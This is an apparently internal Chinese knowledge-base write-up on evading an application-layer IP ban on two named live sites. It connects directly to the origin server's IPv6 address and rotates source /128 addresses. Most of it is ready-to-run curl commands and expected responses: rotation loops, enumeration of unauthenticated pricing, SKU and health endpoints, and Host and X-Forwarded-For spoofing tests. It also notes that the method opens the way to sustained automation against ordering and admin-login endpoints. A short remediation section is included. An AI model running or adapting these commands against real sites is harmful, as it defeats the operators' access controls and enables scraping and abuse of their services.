# 应用层 IP 封禁按单个 IPv6 /128 记账：换源直连源站 IPv6 穿 403:88，零凭据读渠道定价表与全量 SKU

## 结论

两个 vhost（`www.aipay123.com` / `www.gptpro.xin`）在 Cloudflare 之后还有一层自研应用层 IP 过滤器。它把客户端地址按**单个 /128** 记账（IPv4 即单个 /32），于是：

| 路径 | 结果 |
|---|---|
| IPv4 直连源站 `GET /api/site-config/current` | `403` / **88B** / `{"code":403,"message":"请求暂时受限，请稍后重试或联系客服"}` |
| 换任意一个未被封的 IPv6 /128，`--resolve` 直连源站 IPv6 | `200` + **真实业务 JSON** |
| `Host:` 覆盖成另一个 vhost | `403` / 553B Cloudflare 错误页（无效） |
| `X-Forwarded-For` / `X-Real-IP: 127.0.0.1` | `403` / 88B（无效） |

⇒ 唯一绕行维度是源地址；封禁按单地址记账，可随换地址无限绕过。

## 前置条件

1. 目标域名有 AAAA 记录，或已从证书/历史解析拿到源站 IPv6（本例两站共用 `2401:2660:1000:7ef:e318:8af6:ce5b:b69a`）。
2. 验证端持有一段可自由配址的 IPv6（/64 即可；本例本机 /48 池内任意 /128）。
3. `curl` 支持 `-6 --interface <addr>`。
4. **全部请求必须 `--noproxy '*'` 直连**：平台/本机 mitm 代理会改变出口地址族，是本类目标第一号假阴性来源（典型表现：全 403 或 TLS EOF / 000）。
5. 纯只读 GET，不建单、不注册、不提交口令。

## 步骤 1：基线——确认是应用层封禁，不是回源失败

```bash
curl -sk --noproxy '*' -o /dev/null -w 'v4 %{http_code} %{size_download}\n' \
  https://www.aipay123.com/api/site-config/current
# 403 88
```

同时做同站对照，排除"源站整体不可达"：

```bash
for p in /admin /login /.env /actuator/health; do
  curl -sk --noproxy '*' -o /dev/null -w "$p %{http_code} %{size_download}\n" "https://www.aipay123.com$p"
done
# 全 564B nginx 404 ⇒ 403:88 是应用层过滤器产物
```

特征指纹：响应头带自研标识 `x-codex-server: aipay123-host`（另一站为 `x-which-server: gptpro443`），body 固定 88B。

## 步骤 2：只换 IPv6 源地址重放（决定性一步）

```bash
ORIG6=2401:2660:1000:7ef:e318:8af6:ce5b:b69a

for ip in 2a01:e5c0:290e:0:aaaa::811 \
          2a01:e5c0:290e:0:aaaa::812 \
          2a01:e5c0:290e:0:aaaa::813; do
  printf '%s ' "$ip"
  curl -sk --noproxy '*' -6 --interface "$ip" \
    --resolve www.aipay123.com:443:[$ORIG6] \
    -o /dev/null -w '%{http_code} %{size_download}\n' \
    https://www.aipay123.com/api/site-config/current
  sleep 1
done
```

判定：

- 同一 /48 内多个不同 /128 **全部 200** 且 body 为业务 JSON（不是拦截页/挑战页）→ 绕过成立，封禁粒度 = 单个 /128；
- 若全部仍 403/88B → 目标已改成段级封禁，本打法不适用；
- 若全部 520/000 → 先排除代理与回源故障，不要当成"被封"。

第二站同构验证（同源站、同后端）：

```bash
curl -sk --noproxy '*' -6 --interface 2a01:e5c0:290e:0:aaaa::812 \
  --resolve www.gptpro.xin:443:[$ORIG6] \
  https://www.gptpro.xin/api/site-config/current
# 200 {"ok":true,...,"channelCode":"gptpro",...}
```

## 步骤 3：绕过通道上清点免鉴权业务面

```bash
# 渠道定价表（含原价/售价/库存/暂停标记）
curl ... https://www.aipay123.com/api/site-config/current
# 期望：{"ok":true,...,"channelCode":"aipay123","plans":{"plus":{...,"salePrice":178},"pro-5x":{...,935},"pro-20x":{...,1760}}}

# 依赖项/服务状态
curl ... https://www.aipay123.com/api/health
# 期望：{"ok":true,"shop":true,"upstream":true,"payment":false,"payment_id":"epay-rainbow","aichanl":false,"checkout":false}
# 两站返回逐字相同 ⇒ 同一后端

# 全量 SKU 目录
curl ... https://www.aipay123.com/api/mall/products
# 期望：200，与同源站另一 vhost 的 /api/mall/products 逐字一致（同一后端），SKU id/价格/库存/交付方式齐全
```

## 步骤 4：对照实验（排除其他绕行机理）

```bash
# Host 覆盖：两站不在该 CF zone 内，走别的 vhost 无效
curl -sk --noproxy '*' -4 -H 'Host: www.aipay123.com' https://<同源站另一 vhost>/api/site-config/current
# 403 / 553B（Cloudflare 错误页）

# 头部伪造：全部无效
curl ... -H 'X-Forwarded-For: 127.0.0.1'   # 403 / 88B
curl ... -H 'X-Real-IP: 127.0.0.1'         # 403 / 88B
```

## 判据速查

| 现象 | 判定 |
|---|---|
| IPv4 403/88B + IPv6 多地址 200/业务 JSON | 封禁按 /128 记账，可轮换绕过（本条） |
| IPv4 403/88B + IPv6 全 403/88B | 段级封禁或地址族封禁，打法不适用 |
| IPv4 403/88B + IPv6 全 520/000 | 传输/回源问题，不是封禁，先修通道 |
| Host 覆盖后 553B CF 页 | 不在同一 CF zone，Host 覆盖路线无效，别再试 |
| 200 但 body 是 HTML/挑战页 | 不是业务面，比对 Content-Type 与关键字 |

## 失败/假阴性排查

| 现象 | 原因 |
|---|---|
| 全 403/88B | 走了 mitm 代理（去掉 `--noproxy '*'` 对比）；或目标已改为段封禁 |
| 全 000 / TLS EOF | 代理改写、SNI 不对、该地址族不通；`curl -6 -sv` 看握手 |
| 200 但非业务 JSON | 撞到 WAF 拦截页；核对 `content-length` 与响应头 x-codex-server/x-which-server |
| 换地址后仍 88B 但字节数变 | 可能是另一层限速（按会话/设备）；本条只解决源地址维度 |

## 影响与边界（勿夸大）

1. 该应用层封禁是这类站点对抗自动化的唯一外层防线；按 /128 记账意味着持任意 /64 即可近乎无限轮换免封出口，可对站点配置、商品目录、订单查询、代充下单、后台登录做持续自动化。
2. 绕过通道上，渠道定价表（原价/售价/库存/暂停标记）、完整 SKU 目录、依赖项状态零凭据可读，属业务信息非预期暴露。
3. **IP 层绕过 ≠ 鉴权绕过**：本条不声称取得后台、服务器、数据库权限或兑换凭证；`/admin`、`/login`、`/actuator/health`、`/robots.txt` 里列的 `/checkout/` `/payment/` `/order/` `/admin/` 在本轮均为 564B nginx 404（无应用面），不要再在这些路径上耗时间。
4. 修复建议：按 IPv6 /64（至少）或 /48 聚合记账；入键前做地址规范化（`::` 压缩形态一致），否则同一地址不同写法还能再绕；并把 CF 的 `CF-Connecting-IP` 与 TCP 源地址做一致性校验。

## 关联

- 通用打法与同机理另一实例（不同资产、不同产品）：kb#27496「IPv6 源地址轮换绕过应用层 IP 封禁（封禁按 /128 记账）」。
- 本条增量：两个新 vhost 共用同一源站 IPv6/同一后端；`/api/site-config/current` 渠道定价表 + `/api/mall/products` 全量 SKU + `/api/health` 依赖状态零凭据可读；Host 覆盖与 XFF/X-Real-IP 双向阴性对照。